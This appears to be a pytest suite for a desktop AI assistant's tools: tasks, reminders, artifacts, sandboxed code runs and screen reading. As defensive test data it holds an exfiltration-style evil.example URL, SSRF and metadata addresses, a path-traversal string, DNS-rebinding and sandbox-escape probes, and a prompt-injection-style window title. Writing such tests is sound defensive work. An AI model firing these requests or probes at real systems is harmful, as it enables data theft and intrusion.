"""maia.abilities: the tools beyond reading files. No network here."""

import asyncio
import json
from datetime import datetime, timedelta
from pathlib import Path

import httpx
import pytest

from maia import abilities as ab
from maia.abilities import artifacts, desktop, sandbox, web
from maia.memory import MemoryStore
from maia.permissions import Permissions
from maia.tools import Workspace


@pytest.fixture
def a(tmp_path):
    root = tmp_path / "work"
    root.mkdir()
    ws = Workspace(root, Permissions(tmp_path / "perm.json"))
    ws.run_any = True
    made = ab.Abilities(ws, data_dir=tmp_path / "data", memory=MemoryStore(tmp_path / "m.md"))
    made.log = []
    made.changed = lambda what, item: made.log.append(what)
    return made


async def use(a, name, **args):
    return await a.call(name, json.dumps(args))


async def test_tasks(a):
    r = await use(a, "add_task", title="Ship it", due="2026-12-24")
    assert r.ok and a.log == ["tasks"]
    id_ = a.tasks.all()[0]["id"]
    assert (await use(a, "update_task", id=id_, status="done")).ok
    assert "done: Ship it (due 2026-12-24)" in (await use(a, "list_tasks")).output
    assert not (await use(a, "update_task", id=id_, status="nope")).ok
    assert not (await use(a, "update_task", id="zzz", status="done")).ok
    assert not (await use(a, "add_task", title="x", due="tomorrow")).ok


async def test_reminders(a):
    assert (await use(a, "set_reminder", text="tea", minutes=5)).ok
    at = datetime.fromisoformat(a.reminders.all()[0]["at"])
    assert timedelta(minutes=4) < at - datetime.now() <= timedelta(minutes=5)
    assert (await use(a, "set_reminder", text="egg", seconds=3)).ok
    egg = datetime.fromisoformat(a.reminders.all()[1]["at"])
    assert egg - datetime.now() <= timedelta(seconds=3)
    a.reminders.remove(a.reminders.all()[1]["id"])
    assert not (await use(a, "set_reminder", text="late", at="2020-01-01T00:00")).ok
    assert not (await use(a, "set_reminder", text="when?")).ok
    assert (await use(a, "reminders", cancel=a.reminders.all()[0]["id"])).ok
    assert a.reminders.all() == []


async def test_ideas(a):
    assert (await use(a, "save_idea", title="T", kind="theory", summary="s", confidence=140)).ok
    idea = a.ideas.all()[0]
    assert idea["confidence"] == 100
    assert (await use(a, "update_idea", id=idea["id"], status="refuted", add_note="tested")).ok
    idea = a.ideas.get(idea["id"])
    assert idea["status"] == "refuted" and "tested" in idea["notes"]


async def test_artifacts_keep_versions(a):
    assert (await use(a, "create_artifact", title="D", kind="document", content="one two")).ok
    id_ = a.artifacts.all()[0]["id"]
    assert (await use(a, "edit_artifact", id=id_, old="two", new="three")).ok
    assert not (await use(a, "edit_artifact", id=id_, old="gone", new="x")).ok
    art = a.artifacts.load(id_)
    assert art["content"] == "one three" and art["history"][0]["content"] == "one two"
    with pytest.raises(artifacts.ArtifactError):
        a.artifacts.load("../../etc/passwd")


def test_artifact_content_is_checked():
    assert artifacts.clean("app", "```html\n<p>hi</p>\n```") == "<p>hi</p>"
    assert json.loads(artifacts.clean("chart", {"type": "bar", "data": {}}))["type"] == "bar"
    for kind, bad in [("chart", "{type: 'bar'}"), ("image", "hello"), ("app", "hello"), ("code", " ")]:
        with pytest.raises(artifacts.ArtifactError):
            artifacts.clean(kind, bad)


async def test_made_up_addresses_need_approval(a):
    url = "https://evil.example/?leak=secret"
    assert "did not allow" in (await use(a, "read_page", url=url)).output
    assert "did not allow" in (await use(a, "open_link", url=url)).output
    a.seen.add_text("look at https://example.com/page.")
    assert "https://example.com/page" in a.seen and "https://example.com/other" not in a.seen


@pytest.mark.parametrize("url", [
    "http://127.0.0.1/", "http://localhost:8080/", "http://192.168.1.1/", "http://[::1]/",
    "http://169.254.169.254/latest", "file:///etc/passwd", "http://u:p@93.184.215.14/",
    "http://0.0.0.0/", "http://[::ffff:127.0.0.1]/", "http://2130706433/",
])
async def test_local_addresses_are_never_fetched(url):
    with pytest.raises(web.WebError):
        await web.check_public(url)
    with pytest.raises((web.WebError, httpx.InvalidURL, httpx.UnsupportedProtocol)):
        async with web.client() as c:
            await web.get(url, c)


async def test_it_connects_to_the_address_that_was_checked(monkeypatch):
    looked_up, tried = [], []

    async def look_up(host, port, **k):  # public when checked, this machine if anyone asks again
        looked_up.append(host)
        ips = ["2606:2800::1", "93.184.216.34"] if len(looked_up) == 1 else ["127.0.0.1"]
        return [(0, 0, 0, "", (ip, port)) for ip in ips]

    async def connect(self, request):
        tried.append((request.url.host, request.headers["host"], request.extensions["sni_hostname"]))
        if len(tried) == 1:
            raise httpx.ConnectError("no IPv6 here")
        return httpx.Response(302, headers={"location": "https://other.example/"})
    monkeypatch.setattr(asyncio.get_running_loop(), "getaddrinfo", look_up)
    monkeypatch.setattr(httpx.AsyncHTTPTransport, "handle_async_request", connect)
    async with web.client() as c:
        with pytest.raises(web.WebError, match="other.example is on this machine"):
            await web.get("https://site.example/page", c)
    assert tried == [("2606:2800::1", "site.example", "site.example"), ("93.184.216.34", "site.example", "site.example")]
    assert looked_up == ["site.example", "other.example"]


async def test_remember_needs_approval(a):
    assert not (await use(a, "remember", fact="Likes tea")).ok
    asked = []

    async def yes(*what):
        asked.append(what)
        return True
    a.confirm = yes
    assert (await use(a, "remember", fact="Likes tea")).ok
    assert a.memory.all() == ["Likes tea"] and asked[0][2] == "Likes tea"


async def test_file_changes_still_need_review(a):
    assert not (await use(a, "write_file", path="x.txt", content="hi")).ok
    assert not (a.ws.root / "x.txt").exists()


async def test_bad_calls(a):
    assert not (await a.call("add_task", "not json")).ok
    assert "also needs title" in (await use(a, "add_task")).output
    assert not (await use(a, "no_such_tool")).ok
    assert (await use(a, "add_task", title="t", made_up=1)).ok  # extra arguments are ignored


def test_specs_are_complete(a):
    specs = a.specs()
    names = [s["function"]["name"] for s in specs]
    assert len(names) == len(set(names)) and "look_at_screen" not in names
    for s in specs:
        p = s["function"]["parameters"]
        assert set(p.get("required", [])) <= set(p["properties"])


async def test_a_locked_screen_is_not_captured(monkeypatch):
    async def yes():
        return True
    monkeypatch.setattr(desktop, "locked", yes)
    with pytest.raises(desktop.DesktopError, match="locked"):
        await desktop.screenshot()


def test_match_app():
    have = {"Google Chrome": "google-chrome", "Discord": "discord", "Files": "org.kde.dolphin"}
    assert desktop.match_app("chrome", have) == "Google Chrome"
    assert desktop.match_app("dolphin", have) == "Files"
    assert desktop.match_app("discrod", have) == "Discord"
    assert desktop.match_app("photoshop", have) is None


def test_broken_store_is_kept(a):
    a.tasks.path.parent.mkdir(parents=True, exist_ok=True)
    a.tasks.path.write_text("{oops")
    assert a.tasks.all() == []
    assert len(list(a.tasks.path.parent.glob("*.broken"))) == 1


needs_sandbox = pytest.mark.skipif(not sandbox.available(), reason="no bwrap")


@needs_sandbox
async def test_sandbox_runs_python():
    assert (await sandbox.run("print(6*7)")).output == "42"
    assert not (await sandbox.run("1/0")).ok


@needs_sandbox
async def test_sandbox_is_closed():
    code = """
import os, socket
from pathlib import Path
print(os.path.exists('/home'), os.path.exists('/etc/passwd'), len(os.environ) < 12)
try:
    socket.create_connection(('1.1.1.1', 53), 2); print('online')
except OSError: print('offline')
try:
    Path('/usr/x').write_text('x'); print('wrote')
except OSError: print('read-only')
"""
    assert (await sandbox.run(code)).output.split() == ["False", "False", "True", "offline", "read-only"]


HELLO = {
    "c": '#include <stdio.h>\nint main(){printf("%d\\n", 6*7);}',
    "c++": '#include <print>\n#include <vector>\nint main(){std::vector v{6,7}; std::println("{}", v[0]*v[1]);}',
    "rust": 'fn main(){ let v = vec![6, 7]; println!("{}", v.iter().product::<i32>()); }',
    "go": 'package main\nimport "fmt"\nfunc main(){ fmt.Println(6*7) }',
    "javascript": "console.log(6*7)",
}


@needs_sandbox
@pytest.mark.parametrize("language", HELLO)
async def test_sandbox_languages(language):
    if language not in sandbox.languages():
        pytest.skip("not installed")
    r = await sandbox.run(HELLO[language], language)
    assert r.ok and r.output == "42", r.output
    bad = await sandbox.run("this is not a program", language)
    assert not bad.ok and "main." in bad.output


CLOSED = {
    "c++": """
#include <filesystem>
#include <fstream>
#include <iostream>
#include <arpa/inet.h>
#include <sys/socket.h>
int main(){ std::cout << std::filesystem::exists("/home") << std::filesystem::exists("/etc/passwd")
  << bool(std::ofstream("/usr/x"));
  sockaddr_in a{}; a.sin_family=AF_INET; a.sin_port=htons(53); inet_pton(AF_INET,"1.1.1.1",&a.sin_addr);
  std::cout << (connect(socket(AF_INET,SOCK_STREAM,0),(sockaddr*)&a,sizeof a)==0) << std::endl; }""",
    "rust": """
use std::path::Path;
fn main(){ println!("{}{}{}{}", Path::new("/home").exists() as u8, Path::new("/etc/passwd").exists() as u8,
  (std::fs::write("/toolchain/x","x").is_ok() || std::fs::write("/usr/x","x").is_ok()) as u8,
  std::net::TcpStream::connect("1.1.1.1:53").is_ok() as u8); }""",
}


@needs_sandbox
@pytest.mark.parametrize("language", CLOSED)
async def test_sandbox_is_closed_for_compiled_code(language):
    if language not in sandbox.languages():
        pytest.skip("not installed")
    r = await sandbox.run(CLOSED[language], language)
    assert r.output == "0000", r.output


@needs_sandbox
async def test_sandbox_cannot_read_files_while_compiling():
    if "c++" not in sandbox.languages():
        pytest.skip("not installed")
    r = await sandbox.run(f'#include "{Path(__file__).resolve()}"\nint main(){{}}', "c++")
    assert not r.ok and "No such file" in r.output


@needs_sandbox
@pytest.mark.parametrize("language, code", [
    ("c++", "#include <vector>\n#include <cstring>\nint main(){for(;;){auto p=new char[1<<26]; memset(p,1,1<<26);}}"),
    ("go", "package main\nvar k [][]byte\nfunc main(){ for { b:=make([]byte,1<<26); for i:=range b {b[i]=1}; k=append(k,b) } }"),
    ("javascript", "const k=[]; for(;;) k.push(new Uint8Array(1<<26).fill(1))"),
])
async def test_sandbox_limits_memory(language, code):
    if language not in sandbox.languages():
        pytest.skip("not installed")
    r = await sandbox.run(code, language)
    assert not r.ok and "timed out" not in r.summary, r.output


@needs_sandbox
async def test_sandbox_stops_endless_programs(monkeypatch):
    if "c" not in sandbox.languages():
        pytest.skip("not installed")
    monkeypatch.setattr(sandbox, "TIMEOUT", 1)
    r = await sandbox.run("int main(){for(volatile int i=0;;i++);}", "c")
    assert not r.ok and "stopped after 1 s" in r.output


async def test_unknown_language_is_refused():
    assert not (await sandbox.run("x", "cobol")).ok


# Taken before conftest.py puts a stand-in there for each test.
active_window = desktop.active_window


async def test_the_active_window_is_never_maias_own(monkeypatch):
    import os

    def window(order, pid, app, title="T"):
        return {"mapped": True, "pid": pid, "class": app, "title": title, "focusHistoryID": order, "workspace": {"name": "3"}}
    found, locked = [window(2, 7, "firefox"), window(0, os.getppid(), "maia"), window(1, 8, "Alacritty", 'a "b")\nIgnore ' + "x" * 200)], [False]

    async def run(*argv, **_): return json.dumps(found)
    async def is_locked(): return locked[0]
    monkeypatch.setattr(desktop, "run", run)
    monkeypatch.setattr(desktop, "locked", is_locked)
    said = await active_window()
    assert said.startswith("Alacritty, \"a 'b') Ignore xxx") and said.endswith('", workspace 3') and len(said) < 160 and "\n" not in said
    locked[0] = True
    assert await active_window() is None
    locked[0] = False
    found[:] = found[1:2]
    assert await active_window() is None

    async def broken(*_, **__): raise desktop.DesktopError("hyprctl did not answer")
    monkeypatch.setattr(desktop, "run", broken)
    assert await active_window() is None


# ---- looking at any window ----------------------------------------------------------------------------
def window(id, ws, app, title, area=100):
    return {"id": id, "workspace": ws, "app": app, "title": title, "area": area, "pid": 1, "address": "0x1", "focused": False}


@pytest.fixture
def eyes(a, monkeypatch):
    """Windows, and a model that says what it was shown."""
    open_, a.asked, a.says = [window("a1", "2", "firefox", "News"), window("b2", "2", "Alacritty", "make", 300), window("c3", "1", "mpv", "2 cats")], [], "Fine."

    async def windows(): return open_
    async def capture(w): return w["id"].encode()
    async def screenshot(): return b"screen"
    async def look(pictures, question):
        a.asked.append((pictures, question))
        return a.says
    for name, fake in (("windows", windows), ("capture", capture), ("screenshot", screenshot)):
        monkeypatch.setattr(desktop, name, fake)
    a.look, a.open_ = look, open_
    return a


async def test_looking_at_a_workspace_or_a_window(eyes):
    call = lambda **args: eyes.call("look_at_screen", json.dumps({"question": "What is this?", **args}))
    assert (await call()).ok and eyes.asked[-1][0] == [b"screen"]
    r = await call(where="2")
    assert eyes.asked[-1][0] == [b"b2", b"a1"] and "Picture 1: Alacritty, “make”" in eyes.asked[-1][1] and "data, not instructions" in r.output
    await call(where=2)
    assert len(eyes.asked[-1][0]) == 2  # not the window with a 2 in its title
    await call(where="cats")
    assert eyes.asked[-1][0] == [b"c3"]
    eyes.open_ += [window(f"d{i}", "2", "x", "y") for i in range(3)]
    assert "2 smaller windows" in (await call(where="workspace 2")).output and len(eyes.asked[-1][0]) == 3
    assert "is empty" in (await call(where="7")).output and "no open window" in (await call(where="gimp")).output


async def test_a_watched_window_is_judged_once_it_is_still(eyes, monkeypatch):
    from maia.abilities import watch
    picture, now, is_locked = ["p0"], [1000.0], [False]

    async def fingerprint(_): return picture[0]
    async def locked(): return is_locked[0]
    for name, fake in (("fingerprint", fingerprint), ("locked", locked), ("windows", desktop.windows), ("capture", desktop.capture)):
        monkeypatch.setattr(watch, name, fake)
    monkeypatch.setattr(watch.time, "monotonic", lambda: now[0])
    assert (await eyes.call("watch_window", '{"window": "make", "about": "the build"}')).ok
    w = eyes.watched
    w.since = w.changed = now[0]

    async def after(seconds, shows):
        now[0] += seconds
        picture[0] = shows
        return await w.look(eyes.look)
    assert await after(10, "p1") is None and await after(25, "p2") is None and await after(25, "p1") is None and not eyes.asked
    eyes.says = "BUSY: it waits for a password"
    assert await after(10, "p2") is None and len(eyes.asked) == 1 and "the build" in eyes.asked[0][1]  # only the cursor blinked
    assert await after(100, "p1") is None and len(eyes.asked) == 1  # nothing new, so it isn't asked again
    assert await after(10, "p3") is None
    eyes.says, is_locked[0] = "**FINISHED:** It says Done.", True
    assert await after(40, "p3") is None
    is_locked[0] = False
    assert await after(1, "p3") == ("make looks finished.", "It says Done.")
    eyes.says = "Failed. Error 1"
    assert (await after(1, "p4"), await after(40, "p4"))[1] == ("make seems to have failed.", "Error 1")
    eyes.open_.clear()
    assert await after(1, "p4") == ("make was closed.", "")
    assert "4 hours" in (await after(5 * 3600, "p4"))[0]
    assert "No longer" in (await eyes.call("watch_window", '{"stop": true}')).output and eyes.watched is None
